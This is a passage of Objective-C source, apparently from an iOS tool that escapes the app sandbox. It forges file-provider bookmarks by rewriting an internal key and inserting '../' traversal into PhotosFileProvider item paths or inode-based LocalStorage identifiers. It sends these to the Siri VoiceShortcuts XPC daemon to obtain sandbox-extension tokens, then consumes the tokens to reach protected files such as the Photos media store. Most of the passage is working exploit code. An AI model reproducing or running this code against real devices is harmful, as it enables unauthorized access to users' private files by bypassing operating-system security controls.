        if (fstat(descriptor, &own) == 0) upper = (uint64_t)own.st_ino + 1200000;
        close(descriptor);
        unlink(probe.fileSystemRepresentation);
    }
    if (!upper) upper = 1500000;

    gLastSweep = [NSDate timeIntervalSinceReferenceDate];
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:6];
    char buffer[4096];
    for (uint64_t inode = 1; inode <= upper; inode++) {
        @autoreleasepool {
            if (!(inode % 4096) && deadline.timeIntervalSinceNow < 0) break;
            if (GXHDFsGetPath(buffer, sizeof(buffer), volume.f_fsid, inode) <= 0) continue;
            NSString *name = [NSString stringWithUTF8String:buffer];
            if (!name.length) continue;
            gInodeMap[name] = @(inode);
            if ([name hasPrefix:@"/private"]) {
                gInodeMap[[@"/var" stringByAppendingString:[name substringFromIndex:8]]] = @(inode);
            }
        }
    }
    NSNumber *found = gInodeMap[path];
    if (!found) gInodeMisses[path] = @YES;
    GXHLog(@"inode lookup for %@: %@ (%lu paths cached)", path, found ?: @"miss", (unsigned long)gInodeMap.count);
    return found;
}

#pragma mark - public entry points

@implementation GXHotd0gAccess

+ (NSString *)backendTag { return GXHDBuildTag; }

+ (BOOL)supported {
#if TARGET_OS_SIMULATOR
    return NO;
#else
    NSOperatingSystemVersion version = NSProcessInfo.processInfo.operatingSystemVersion;
    return version.majorVersion >= 15 && version.majorVersion <= 27;
#endif
}

+ (BOOL)available {
    if (![self supported]) return NO;
    NSLock *lock = GXHDLock();
    [lock lock];
    // A connection counts as available until a call proves otherwise; NSXPC delivers
    // the daemon's rejection asynchronously, so there is nothing to probe here.
    BOOL ready = GXHDConnectStrategyLocked(gStrategyInUse >= 0 ? gStrategyInUse : 0);
    [lock unlock];
    return ready;
}

+ (void)reset {
    NSLock *lock = GXHDLock();
    [lock lock];
    [gConnection invalidate];
    gConnection = nil;
    gProxy = nil;
    gConnectionState = 0;
    gConnectionError = nil;
    gCarrierState = 0;
    gCarrierCandidates = nil;
    gInodeMap = nil;
    gInodeMisses = nil;
    gLastGrant = nil;
    gStrategyInUse = -1;
    gNextRetry = nil;
    atomic_store(&gInterrupted, false);
    [lock unlock];
}

+ (NSString *)plannedRouteForPath:(NSString *)path {
    NSString *canonical = GXHDNormalizedPath(path);
    if ([canonical hasPrefix:@"/private/var/mobile/Containers/"]) return @"photos";
    if ([canonical isEqualToString:@"/private/var/mobile/Media"] ||
        [canonical hasPrefix:@"/private/var/mobile/Media/"]) return @"photos";
    if (canonical.length) return @"fid";
    return @"none";
}

+ (int64_t)acquirePath:(NSString *)path {
    return [self acquirePath:path route:nil detail:nil];
}

+ (int64_t)acquirePath:(NSString *)path
                 route:(NSString **)route
                detail:(NSDictionary<NSString *, id> **)detail {
    if (route) *route = @"none";
    static dispatch_once_t startOnce;
    dispatch_once(&startOnce, ^{ GXHLog(@"backend %@ · acquire start", GXHDBuildTag); });
    if (![self supported]) return GXHotd0gErrorUnsupported;

    NSString *canonical = GXHDNormalizedPath(path);
    if (!canonical.length) return GXHotd0gErrorOutside;

    NSString *provider = nil;
    NSString *item = nil;
    NSString *routeName = nil;
    if ([canonical hasPrefix:@"/private/var/mobile/Containers/"]) {
        // PhotosFileProvider sits four levels under Containers.
        provider = @"com.apple.mobileslideshow.PhotosFileProvider";
        item = [@"../../../../" stringByAppendingString:
                [canonical substringFromIndex:[@"/private/var/mobile/Containers/" length]]];
        routeName = @"photos";
    } else if ([canonical isEqualToString:@"/private/var/mobile/Media"] ||
               [canonical hasPrefix:@"/private/var/mobile/Media/"]) {
        provider = @"com.apple.mobileslideshow.PhotosFileProvider";
        item = @"../../../../../Media";
        if (canonical.length > [@"/private/var/mobile/Media" length]) {
            item = [item stringByAppendingString:[canonical substringFromIndex:[@"/private/var/mobile/Media" length]]];
        }
        routeName = @"photos";
    } else {
        // LocalStorage resolves `fid=<inode>`; the inode is the only name we need.
        provider = @"com.apple.FileProvider.LocalStorage";
        NSNumber *inode = GXHDInodeForPath(canonical);
        if (!inode) return GXHotd0gErrorNoInode;
        item = [NSString stringWithFormat:@"fid=%@", inode];
        routeName = @"fid";
    }
    if (route) *route = routeName;

    NSLock *lock = GXHDLock();
    [lock lock];
    if (gNextRetry && [gNextRetry timeIntervalSinceNow] > 0) {
        [lock unlock];
        return GXHotd0gErrorConnect;
    }
    if (!GXHDCarriersLocked()) {
        [lock unlock];
        return GXHotd0gErrorCarrier;
    }

    static dispatch_once_t transportOnce;
    dispatch_once(&transportOnce, ^{
        // Control service: if this one answers, the xpc pipeline itself is fine and a
        // refusal on VoiceShortcuts is the service's decision, not our bug.
        NSString *control = GXHDRawPing(@"com.apple.system.logger");
        GXHLog(@"raw ping com.apple.system.logger: %@", control);
        NSString *ping = GXHDRawPing(@"com.apple.siri.VoiceShortcuts.xpc");
        GXHLog(@"raw ping VoiceShortcuts: %@", ping);
        GXHLog(@"client privileges: %@", GXHDClientPrivileges());
        GXHLog(@"%@", GXHDShortcutsInstalled());
        gServiceReachable = [ping hasPrefix:@"reply:"];
        GXHLog(@"siriactionsd reachable at transport level: %d", gServiceReachable);
    });

    NSString *url = nil;
    NSString *failure = nil;
    NSString *carrierUsed = nil;
    NSData *scope = nil;
    int64_t failureCode = GXHotd0gErrorRefused;
    NSInteger start = gStrategyInUse >= 0 ? gStrategyInUse : 0;
    // A service that kills even a bare message will not care about arity or options;
    // stop after two strategies instead of burning twenty seconds on eight.
    NSInteger strategyCount = gServiceReachable ? 8 : 2;
    for (NSInteger n = 0; n < strategyCount && !scope.length; n++) {
        NSInteger strategy = (start + n) % 8;
        atomic_store(&gInterrupted, false);
        if (!GXHDConnectStrategyLocked(strategy)) {
            failureCode = GXHotd0gErrorConnect;
            continue;
        }
        for (NSDictionary *candidate in gCarrierCandidates) {
            // The Photos traversal and LocalStorage both want an empty domain:
            // fp:/<blob>/<provider>//<item> (the empty component still needs its slash).
            NSString *identifier = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@",
                                    candidate[@"blob"], provider, @"", item];
            NSString *rewriteError = nil;
            NSData *forged = GXHDRewriteKey(candidate[@"bookmark"], 0x2070,
                                            [identifier dataUsingEncoding:NSUTF8StringEncoding], &rewriteError);
            if (!forged) {
                GXHLog(@"forge failed on %@: %@", candidate[@"anchor"], rewriteError);
                failureCode = GXHotd0gErrorForge;
                continue;
            }
            GXHLog(@"resolve %@ via %@ (item=%@, fpid=%@, carrier=%@, strategy=%ld)",
                   canonical, provider, item, identifier, candidate[@"anchor"], (long)strategy);
            NSData *candidateScope = nil;
            NSString *candidateURL = nil;
            NSString *candidateFailure = nil;
            atomic_store(&gInterrupted, false);
            BOOL resolved = GXHDResolveLocked(forged, &candidateURL, &candidateScope, &candidateFailure, 2.5);
            if (!resolved && !candidateScope.length) {
                GXHLog(@"strategy %ld carrier %@: %@", (long)strategy, candidate[@"anchor"],
                       candidateFailure ?: @"no scope token");
                failure = candidateFailure;
                failureCode = atomic_load(&gInterrupted) ? GXHotd0gErrorConnect : GXHotd0gErrorRefused;
                if (atomic_load(&gInterrupted)) break;
                continue;
            }
            scope = candidateScope;
            url = candidateURL;
            carrierUsed = candidate[@"anchor"];
            break;
        }
        if (!scope.length && atomic_load(&gInterrupted)) continue;   // daemon closed us: next strategy
    }
    if (!scope.length) {
        // Every strategy died at the same place: back off instead of stalling each read.
        gNextRetry = [NSDate dateWithTimeIntervalSinceNow:60];
        [lock unlock];
        GXHLog(@"no scope for %@ after every strategy (%@)", canonical, failure ?: @"no reply");
        if (gMethodTypes.length) GXHLog(@"daemon protocol types: %@", gMethodTypes);
        return failureCode;
    }

    NSString *tokenClass = GXHDTokenClass(scope);
    int64_t handle = GXHDConsumeToken(scope);
    [lock unlock];

    NSString *resolvedCanonical = GXHDNormalizedPath([url stringByStandardizingPath]);
    BOOL matches = [resolvedCanonical isEqualToString:canonical];
    BOOL reachable = access(canonical.fileSystemRepresentation, F_OK) == 0;
    BOOL readable = access(canonical.fileSystemRepresentation, R_OK) == 0;
    BOOL writable = access(canonical.fileSystemRepresentation, W_OK) == 0;
    // A token that resolved elsewhere is worse than no token. Even if the requested
    // path happens to be reachable (for example read-only SystemGroup metadata), the
    // scope must never be handed back as if it covered the target.
    BOOL discarded = NO;
    if (handle >= 0 && !matches) {
        GXHLog(@"discard %@: token resolved to %@ (expected %@)",
               canonical, resolvedCanonical.length ? resolvedCanonical : @"?", canonical);
        if (GXHDRelease) GXHDRelease(handle);
        handle = GXHotd0gErrorRefused;
        discarded = YES;
    }
    GXHLog(@"grant %@ token=%@ handle=%lld resolved=%@ reachable=%d r=%d w=%d",
           canonical, tokenClass, (long long)handle,
           resolvedCanonical.length ? resolvedCanonical : @"?", reachable, readable, writable);

    NSDictionary *snapshot = @{@"path": canonical, @"route": routeName, @"provider": provider,
                               @"item": item, @"carrier": carrierUsed ?: @"",
                               @"failure": failure ?: @"", @"tokenClass": tokenClass, @"handle": @(handle),
                               @"resolved": resolvedCanonical ?: @"", @"readable": @(readable),
                               @"writable": @(writable), @"reachable": @(reachable),
                               @"matches": @(matches)};
    NSLock *snapshotLock = GXHDLock();
    [snapshotLock lock];
    gLastGrant = [NSMutableDictionary dictionaryWithDictionary:snapshot];
    [snapshotLock unlock];

    if (detail) *detail = gLastGrant;
    if (handle < 0) return discarded ? GXHotd0gErrorRefused : GXHotd0gErrorConsume;
    return handle;
}

+ (int64_t)acquireDirectBookmarkPath:(NSString *)path {
    NSString *canonical = GXHDNormalizedPath([path stringByStandardizingPath]);
    if (!canonical.length) return GXHotd0gErrorOutside;
    NSError *bookmarkError = nil;
    NSData *bookmark = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                           includingResourceValuesForKeys:nil
                                                            relativeToURL:nil error:&bookmarkError];
    if (!bookmark.length) {
        GXHLog(@"direct bookmark unavailable for %@: %@", canonical,
               bookmarkError.localizedDescription ?: @"missing");
        return GXHotd0gErrorCarrier;
    }
    NSLock *lock = GXHDLock();
    [lock lock];
    @try {
        if (!gProxy) {
            NSInteger strategy = gStrategyInUse >= 0 ? gStrategyInUse : 0;
            if (!GXHDConnectStrategyLocked(strategy)) {
                GXHLog(@"direct bookmark connect failed for %@", canonical);
                return GXHotd0gErrorConnect;
            }
        }
        NSString *url = nil;
        NSString *failure = nil;
        NSData *scope = nil;
        BOOL resolved = GXHDResolveLocked(bookmark, &url, &scope, &failure, 6);
        if (!resolved && !scope.length) {
            GXHLog(@"direct bookmark resolve failed for %@: %@", canonical, failure ?: @"no scope token");
            return GXHotd0gErrorRefused;
        }
        int64_t handle = GXHDConsumeToken(scope);
        NSString *resolvedCanonical = GXHDNormalizedPath([url stringByStandardizingPath]);
        BOOL matches = [resolvedCanonical isEqualToString:canonical];
        GXHLog(@"direct bookmark %@ token=%@ handle=%lld resolved=%@ matches=%d",
               canonical, GXHDTokenClass(scope), (long long)handle,
               resolvedCanonical.length ? resolvedCanonical : @"?", matches);
        if (handle >= 0 && !matches) {
            GXHLog(@"discard direct bookmark token for %@: resolved to %@", canonical, resolvedCanonical ?: @"?");
            if (GXHDRelease) GXHDRelease(handle);
            return GXHotd0gErrorRefused;
        }
        if (handle < 0) return GXHotd0gErrorConsume;
        return handle;
    } @finally {
        [lock unlock];
    }
}

+ (NSDictionary<NSString *, id> *)diagnostics {
    NSLock *lock = GXHDLock();
    [lock lock];
    NSDictionary *state = @{
        @"supported": @([self supported]),
        @"connected": @(gConnectionState == 1),
        @"connectionError": gConnectionError ?: @"",
        @"machProbe": gProbeText ?: @"",
        @"realProtocol": @(gRealProtocol),
        @"completionArity": @(gCompletionArity),
        @"carrier": @(gCarrierState == 1),
        @"carrierAnchors": @(gCarrierCandidates.count),
        @"realBlobCarrier": @([gCarrierCandidates.firstObject[@"realBlob"] boolValue]),
        @"lastGrant": gLastGrant ?: @{},
    };
    [lock unlock];
    return state;
}

+ (NSString *)descriptionForError:(int64_t)code {
    switch (code) {
        case GXHotd0gErrorUnsupported: return @"splork is unavailable on this build";
        case GXHotd0gErrorConnect: return @"VoiceShortcuts.xpc did not answer";
        case GXHotd0gErrorCarrier: return @"no usable carrier bookmark";
        case GXHotd0gErrorForge: return @"bookmark rewrite failed";
        case GXHotd0gErrorRefused: return @"the daemon refused the bookmark";
        case GXHotd0gErrorTimeout: return @"the daemon did not reply in time";
        case GXHotd0gErrorNoInode: return @"target inode is unknown";
        case GXHotd0gErrorConsume: return @"the scope token was rejected";
        case GXHotd0gErrorOutside: return @"target is outside every reachable root";
        default: return @"unknown splork failure";
    }
}

@end

#pragma mark - access route selection

GXAccessRoute GXAccessRouteSelected(void) {
    NSNumber *stored = [NSUserDefaults.standardUserDefaults objectForKey:GXAccessRouteDefaultsKey];
    NSInteger value = stored ? stored.integerValue : GXAccessRouteAuto;
    if (value < GXAccessRouteAuto || value > GXAccessRouteWorseQuery) value = GXAccessRouteAuto;
    return (GXAccessRoute)value;
}

void GXSetAccessRoute(GXAccessRoute route) {
    if (route < GXAccessRouteAuto || route > GXAccessRouteWorseQuery) route = GXAccessRouteAuto;
    [NSUserDefaults.standardUserDefaults setInteger:route forKey:GXAccessRouteDefaultsKey];
    // Switching routes invalidates the previous connection / carrier / inode caches.
    [GXHotd0gAccess reset];
}

NSString *GXAccessRouteName(GXAccessRoute route) {
    switch (route) {
        case GXAccessRouteHotd0g: return @"splork";
        case GXAccessRouteWorseQuery: return @"worse_query";
        default: return @"auto";
    }
}
